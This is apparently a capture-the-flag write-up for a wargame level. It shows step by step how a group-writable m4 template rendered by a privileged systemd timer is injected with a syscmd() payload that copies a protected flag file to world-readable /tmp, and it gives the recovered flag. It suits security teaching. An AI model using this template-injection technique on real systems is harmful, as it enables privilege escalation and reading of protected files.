# level04 — m4 template injection (syscmd)

## Flag
ne2searoevaevoem4ov4ar8ap

## Context
- systemd timer babel.timer runs every 30s, as flag04:
  ExecStart=/opt/snowcrash/level04/babel.sh
- babel.sh renders an m4 template as flag04:
  m4 /var/lib/babel/templates/template.m4 > output.conf
- m4 provides the syscmd()/esyscmd() macros, which execute shell commands.
- template.m4 is -rw-rw-r-- root babel: the babel group can write it, and
  we are in group babel.

## Walkthrough
id                                          # we are in group babel
find / -user flag04 2>/dev/null | grep -v -e /proc -e /sys
cat /opt/snowcrash/level04/babel.sh         # core line: m4 .../template.m4 > output.conf
systemctl cat babel.service babel.timer     # runs every 30s, as flag04
ls -la /var/lib/babel/templates/            # template.m4 writable by group babel

# back up, then inject an m4 macro that runs as flag04
cp /var/lib/babel/templates/template.m4 /tmp/template.m4.orig
cat >> /var/lib/babel/templates/template.m4 << 'PAYLOAD'
syscmd(`cat /home/flag04/.flag > /tmp/flag04.txt; chmod 666 /tmp/flag04.txt')
PAYLOAD

sleep 35
cat /tmp/flag04.txt
# -> ne2searoevaevoem4ov4ar8ap

# cleanup: restore the original template
cp /tmp/template.m4.orig /var/lib/babel/templates/template.m4

ssh level05@localhost -p 4242

## Security lesson
Template/macro processors (m4, Jinja, ERB, ...) can often execute code
(here via m4 syscmd/esyscmd). Never let an unprivileged user write a template
that a privileged process will render. GTFOBins documents how standard
binaries like m4 can be abused.
